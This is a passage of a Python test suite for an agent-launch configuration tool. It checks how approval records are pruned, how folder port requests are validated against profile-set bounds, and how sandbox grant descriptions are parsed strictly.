    folder = approved(root / "Project" / "P0001 Alpha", store)
    offload(folder)
    assert status_of(folder, store) == "offloaded"

    assert agentconf.prune(root, store) == []

    write(folder / ACCESS_NAME, CONFIG)  # the pull
    assert agentconf.approval_state(folder, CONFIG, store) == "ok"


def test_prune_does_not_turn_revoked_into_absent(tmp_path: Path) -> None:
    """The dangerous one: a record with no config is a REFUSAL, and pruning it is a launch.

    Deleting an approved config must keep refusing. If prune dropped the
    record for want of a config, deleting the file and waiting for a prune
    would be the edit that needs no approval -- on the default profile, which
    the folder never chose.
    """
    store, root = tmp_path / "store.json", tmp_path / "arc"
    folder = approved(root / "Project" / "P0001 Alpha", store)
    (folder / ACCESS_NAME).unlink()
    assert status_of(folder, store) == "revoked"

    assert agentconf.prune(root, store) == []
    assert agentconf.approval_state(folder, None, store) == "revoked"


def _missing(root: Path) -> None:
    shutil.rmtree(root)


def _empty_mountpoint(root: Path) -> None:
    shutil.rmtree(root)
    root.mkdir()


def _a_file(root: Path) -> None:
    shutil.rmtree(root)
    root.write_text("", encoding="utf-8")


@pytest.mark.parametrize("unmount", [_missing, _empty_mountpoint, _a_file])
def test_prune_drops_nothing_when_the_archive_is_not_there(
    tmp_path: Path, unmount: Callable[[Path], None]
) -> None:
    """An unmounted archive looks, record by record, like one whose every folder was deleted.

    The empty directory is the Linux case: the volume goes and its mountpoint
    stays behind.
    """
    store, root = tmp_path / "store.json", tmp_path / "arc"
    approved(root / "Project" / "P0001 Alpha", store)
    approved(root / "Project" / "P0002 Beta", store)
    before = store.read_bytes()
    unmount(root)

    assert agentconf.prune(root, store) == []
    assert store.read_bytes() == before
    assert len(agentconf.read_approvals(store)) == 2


def test_prune_leaves_another_archive_alone(tmp_path: Path) -> None:
    """Records outside the root belong to an archive this call knows nothing about."""
    store = tmp_path / "store.json"
    here = approved(tmp_path / "arc" / "Project" / "P0001 Alpha", store)
    there = approved(tmp_path / "other" / "Project" / "P0001 Alpha", store)
    approved(tmp_path / "arc" / "Project" / "P0002 Stays", store)
    shutil.rmtree(here)
    shutil.rmtree(tmp_path / "other")

    assert [item.folder for item in agentconf.prune(tmp_path / "arc", store)] == [here.resolve()]
    assert str(there.resolve()) in agentconf.read_approvals(store)


def test_prune_finds_its_records_through_a_symlinked_root(tmp_path: Path) -> None:
    """Keys are resolved paths, so a root given by another spelling has to be resolved to match."""
    store, root = tmp_path / "store.json", tmp_path / "arc"
    gone = approved(root / "Project" / "P0001 Alpha", store)
    approved(root / "Project" / "P0002 Stays", store)
    shutil.rmtree(gone)
    (tmp_path / "alias").symlink_to(root)

    assert [item.folder for item in agentconf.prune(tmp_path / "alias", store)] == [gone.resolve()]


def test_prune_dry_run_reports_the_same_list_and_writes_nothing(tmp_path: Path) -> None:
    store, root = tmp_path / "store.json", tmp_path / "arc"
    gone = approved(root / "Project" / "P0001 Alpha", store)
    approved(root / "Project" / "P0002 Stays", store)
    shutil.rmtree(gone)
    before = store.read_bytes()

    predicted = agentconf.prune(root, store, dry_run=True)
    assert [item.folder for item in predicted] == [gone.resolve()]
    assert store.read_bytes() == before

    assert agentconf.prune(root, store) == predicted
    assert str(gone.resolve()) not in agentconf.read_approvals(store)


def test_prune_with_nothing_to_drop_does_not_rewrite_the_store(tmp_path: Path) -> None:
    store, root = tmp_path / "store.json", tmp_path / "arc"
    folder = root / "Project" / "P0001 Alpha"
    folder.mkdir(parents=True)
    write(folder / ACCESS_NAME, CONFIG)
    # Hand-written on one line, so a rewrite through json.dumps(indent=2) shows.
    compact = json.dumps({str(folder.resolve()): {"digest": agentconf.digest(CONFIG)}})
    store.write_text(compact, encoding="utf-8")

    assert agentconf.prune(root, store) == []
    assert store.read_text(encoding="utf-8") == compact


@pytest.mark.parametrize("replacement", ["file", "symlink"])
def test_something_else_standing_where_the_folder_was_is_gone(tmp_path: Path, replacement: str) -> None:
    """A symlink there is gone too: lookups resolve, so nothing reaches the record through it."""
    store, root = tmp_path / "store.json", tmp_path / "arc"
    folder = approved(root / "Project" / "P0001 Alpha", store)
    elsewhere = approved(root / "Project" / "P0002 Elsewhere", store)
    recorded = folder.resolve()  # taken now: once it is a symlink, resolving follows it
    shutil.rmtree(folder)
    if replacement == "file":
        folder.write_text("", encoding="utf-8")
    else:
        # At a folder that HAS a config: followed, this would read as live.
        folder.symlink_to(elsewhere)

    assert [item.folder for item in agentconf.prune(root, store)] == [recorded]
    assert list(agentconf.read_approvals(store)) == [str(elsewhere.resolve())]


@pytest.mark.skipif(os.geteuid() == 0, reason="root may search any directory")
def test_a_folder_that_cannot_be_examined_is_unknown_and_kept(tmp_path: Path) -> None:
    """ "Could not look" is not "looked, and it is not there"."""
    store, root = tmp_path / "store.json", tmp_path / "arc"
    folder = approved(root / "Locked" / "P0001 Alpha", store)
    (root / "Locked").chmod(0o000)
    try:
        assert status_of(folder, store) == "unknown"
        assert agentconf.prune(root, store) == []
    finally:
        (root / "Locked").chmod(0o700)
    assert agentconf.approval_state(folder, CONFIG, store) == "ok"


def test_a_config_that_is_a_dangling_symlink_still_counts_as_present(tmp_path: Path) -> None:
    """It is refused at launch as unsafe, which is a different thing from revoked."""
    store, root = tmp_path / "store.json", tmp_path / "arc"
    folder = approved(root / "Project" / "P0001 Alpha", store)
    (folder / ACCESS_NAME).unlink()
    (folder / ACCESS_NAME).symlink_to("nowhere.toml")
    assert status_of(folder, store) == "live"


def test_list_approvals_is_sorted_and_says_what_became_of_each_folder(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(clock, "now_stamp", lambda: "2026-11-29T00:00:00")
    store, root = tmp_path / "store.json", tmp_path / "arc"
    live = approved(root / "Project" / "P0001 Live", store)
    offloaded = approved(root / "Project" / "P0002 Offloaded", store)
    revoked = approved(root / "Project" / "P0003 Revoked", store)
    gone = approved(root / "Project" / "P0004 Gone", store)
    offload(offloaded)
    (revoked / ACCESS_NAME).unlink()
    shutil.rmtree(gone)
    # Rewritten in reverse, so the order asserted below is the function's own
    # and not the one `approve` happens to write.
    records = agentconf.read_approvals(store)
    store.write_text(json.dumps(dict(reversed(list(records.items())))), encoding="utf-8")

    assert agentconf.list_approvals(store) == [
        agentconf.Approval(live.resolve(), "live", "2026-11-29T00:00:00"),
        agentconf.Approval(offloaded.resolve(), "offloaded", "2026-11-29T00:00:00"),
        agentconf.Approval(revoked.resolve(), "revoked", "2026-11-29T00:00:00"),
        agentconf.Approval(gone.resolve(), "gone", "2026-11-29T00:00:00"),
    ]


def test_list_approvals_of_no_store_is_empty(tmp_path: Path) -> None:
    assert agentconf.list_approvals(tmp_path / "store.json") == []


# ---------------------------------------------------------------------------
# Ports
#
# `ports` is a declarative key, so a folder may carry it -- but a port names a
# reachable service rather than a path inside the archive, and the sandbox
# shares loopback with this machine. The bound lives on the profile, in the
# user config, which a launched agent cannot write.
# ---------------------------------------------------------------------------


def test_a_folder_may_carry_ports(tmp_path: Path) -> None:
    (tmp_path / ACCESS_NAME).write_text("ports = [18000]\n", encoding="utf-8")

    state, access, _ = agentconf.read_access(tmp_path)

    assert state == "ok"
    assert access is not None and access.ports == (18000,)


def test_ports_is_a_declarative_key(tmp_path: Path) -> None:
    """So a file carrying only it is ours, not another tool's."""
    assert "ports" in DECLARATIVE_KEYS
    assert "ports" not in EXECUTABLE_KEYS


def test_a_quoted_port_is_refused(tmp_path: Path) -> None:
    """Not coerced. A folder that learns quoting does not matter here will
    quote something where it does."""
    (tmp_path / ACCESS_NAME).write_text('ports = ["18000"]\n', encoding="utf-8")

    with pytest.raises(ConfigError, match="list of port numbers"):
        agentconf.read_access(tmp_path)


def test_a_boolean_port_is_refused(tmp_path: Path) -> None:
    """`isinstance(True, int)` is true in Python, so [true] would be port 1."""
    (tmp_path / ACCESS_NAME).write_text("ports = [true]\n", encoding="utf-8")

    with pytest.raises(ConfigError, match="list of port numbers"):
        agentconf.read_access(tmp_path)


@pytest.mark.parametrize("port", [0, 65536, -1])
def test_a_port_outside_the_range_is_refused(tmp_path: Path, port: int) -> None:
    (tmp_path / ACCESS_NAME).write_text(f"ports = [{port}]\n", encoding="utf-8")

    with pytest.raises(ConfigError, match="not a port number"):
        agentconf.read_access(tmp_path)


def test_a_profile_without_a_block_allows_no_folder_ports() -> None:
    """Default-closed. Saying nothing must not mean saying yes."""
    profile = agentconf.select_profile({"profile": {"p": {"command": ["echo"]}}}, "p")

    assert profile.folder_ports is None


def test_a_profile_block_is_read_as_a_range() -> None:
    data = {"profile": {"p": {"command": ["echo"], "allow_folder_ports": [18000, 18049]}}}

    assert agentconf.select_profile(data, "p").folder_ports == (18000, 18049)


@pytest.mark.parametrize("block", [[18049, 18000], [18000], [], [18000, 18001, 18002]])
def test_a_malformed_block_is_refused(block: list[int]) -> None:
    data = {"profile": {"p": {"command": ["echo"], "allow_folder_ports": block}}}

    with pytest.raises(ConfigError, match="low, high"):
        agentconf.select_profile(data, "p")


def test_port_placeholder_expands_only_in_port_args() -> None:
    profile = Profile(name="p", command=("run",), port_args=("--port", "{port}"))

    assert agentconf.build_argv(profile, FACTS, ports=[18000]) == ["run", "--port", "18000"]
    with pytest.raises(ConfigError, match="only valid in port arguments"):
        agentconf.substitute(["{port}"], FACTS)


def test_a_profile_without_port_args_cannot_take_ports() -> None:
    profile = Profile(name="p", command=("run",))

    with pytest.raises(ConfigError, match="no 'port_args'"):
        agentconf.build_argv(profile, FACTS, ports=[18000])


def test_a_folder_naming_its_own_port_block_is_refused(tmp_path: Path) -> None:
    """The bound is not something the bounded may set.

    Refused rather than ignored: it would not have taken effect either way --
    the profile is read from the user config -- but a folder whose author
    believes it did is exactly the failure this split exists to prevent.
    """
    (tmp_path / ACCESS_NAME).write_text(
        "ports = [18000]\nallow_folder_ports = [1, 65535]\n", encoding="utf-8"
    )

    assert agentconf.read_access(tmp_path)[:2] == ("forbidden", None)


def test_a_folder_naming_port_args_is_refused(tmp_path: Path) -> None:
    """`port_args` becomes argv, like share_args, so it is an executable key."""
    (tmp_path / ACCESS_NAME).write_text(
        'ports = [18000]\nport_args = ["--port", "{port}"]\n', encoding="utf-8"
    )

    assert agentconf.read_access(tmp_path)[:2] == ("forbidden", None)


# ---------------------------------------------------------------------------
# Grants
#
# A grants file only ever DESCRIBES. Nothing read from one reaches argv, the
# environment or the launch, so the tests here are about honesty rather than
# authority: that a field cannot go missing quietly, that a profile without
# one is not the same as a profile that lost one, and that a folder cannot
# write its own description.
#
# `grants_file` being refused in `.access.toml` is covered already, by the
# parametrized test over every executable key above.
# ---------------------------------------------------------------------------


GRANTS = """\
sandbox = "omp-sandboxed-ops-nix"
store = "whole"
network = "outbound"
packages = ["git", "nix", "ripgrep"]
read = ["$HOME/.ssh/known_hosts"]
write = ["$HOME/.omp"]
masked = ["$HOME/.omp/run"]
ports = [3456, 27224]
share_slots = 3
share_rw_slots = 2
port_slots = 4
notes = ["ssh goes through your forwarded agent"]
"""


def test_grants_round_trip(tmp_path: Path) -> None:
    """Every field, so a renaming in the dataclass cannot silently stop reading one."""
    state, grant, reason = agentconf.read_grants(write(tmp_path / "g.toml", GRANTS))

    assert (state, reason) == ("ok", None)
    assert grant == agentconf.Grant(
        sandbox="omp-sandboxed-ops-nix",
        store="whole",
        network="outbound",
        packages=("git", "nix", "ripgrep"),
        read=("$HOME/.ssh/known_hosts",),
        write=("$HOME/.omp",),
        masked=("$HOME/.omp/run",),
        ports=(3456, 27224),
        share_slots=3,
        share_rw_slots=2,
        port_slots=4,
        notes=("ssh goes through your forwarded agent",),
    )


def test_grants_paths_are_not_expanded(tmp_path: Path) -> None:
    """`$HOME` stays `$HOME`.

    The sandbox expands these itself, at launch, from its own environment.
    Expanding them here would invent a resolution nothing performs, and the
    unexpanded form is the one that can be checked against what built it.
    """
    _, grant, _ = agentconf.read_grants(write(tmp_path / "g.toml", GRANTS))

    assert grant is not None
    assert grant.write == ("$HOME/.omp",)


def test_grants_absent_is_not_corrupt(tmp_path: Path) -> None:
    """Two different things to say, and the display says them differently."""
    assert agentconf.read_grants(tmp_path / "missing.toml") == ("absent", None, None)


def test_grants_that_are_not_toml_are_corrupt(tmp_path: Path) -> None:
    state, grant, reason = agentconf.read_grants(write(tmp_path / "g.toml", "store = [unclosed\n"))

    assert (state, grant) == ("corrupt", None)
    assert reason == "not readable as TOML"


@pytest.mark.parametrize(
    "body",
    [
        'packages = "git"',
        "read = [3]",
        "store = 3",
        "share_slots = true",
        "share_slots = -1",
        "ports = [70000]",
    ],
    ids=[
        "strings-not-a-list",
        "list-of-wrong-type",
        "text-of-wrong-type",
        "bool-count",
        "negative-count",
        "not-a-port",
    ],
)
def test_a_field_of_the_wrong_type_refuses_the_whole_file(tmp_path: Path, body: str) -> None:
    """Strict where `read_access` is tolerant, and the asymmetry is the point.

    A folder config that is not ours must be ignored, because the name is
    unreserved. A grants file is named by your own config, so there is no "not
    ours" case -- and a field dropped for being the wrong type would render
    the grant NARROWER than the real one. That is the single direction a
    description must never fail in.
    """
    state, grant, reason = agentconf.read_grants(write(tmp_path / "g.toml", body + "\n"))

    assert (state, grant) == ("corrupt", None)
    assert reason


def test_grants_ignore_keys_they_do_not_know(tmp_path: Path) -> None:
    """Forward compatibility: a newer builder may add fields.

    The generator and the reader ship separately -- one in a nix
    configuration, one in this package -- so a `g` from before a field existed
    has to keep working rather than call the file corrupt.
    """
    state, grant, _ = agentconf.read_grants(write(tmp_path / "g.toml", GRANTS + 'something_new = "x"\n'))

    assert state == "ok"
    assert grant is not None
    assert grant.sandbox == "omp-sandboxed-ops-nix"


def test_grants_file_must_be_absolute() -> None:
    """A relative one names a different file depending on where `g agent` ran."""
    data = {"profile": {"p": {"command": ["x"], "grants_file": "grants.toml"}}}

    with pytest.raises(ConfigError, match="absolute"):
        agentconf.select_profile(data, "p")


def test_grants_file_expands_a_leading_tilde(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("HOME", str(tmp_path))
    data = {"profile": {"p": {"command": ["x"], "grants_file": "~/share/g.toml"}}}

    assert agentconf.select_profile(data, "p").grants_file == tmp_path / "share" / "g.toml"


def test_a_profile_may_describe_nothing() -> None:
    """`omp-bare` runs an unsandboxed agent; there is no grant to state."""
    data = {"profile": {"p": {"command": ["x"]}}}

    assert agentconf.select_profile(data, "p").grants_file is None
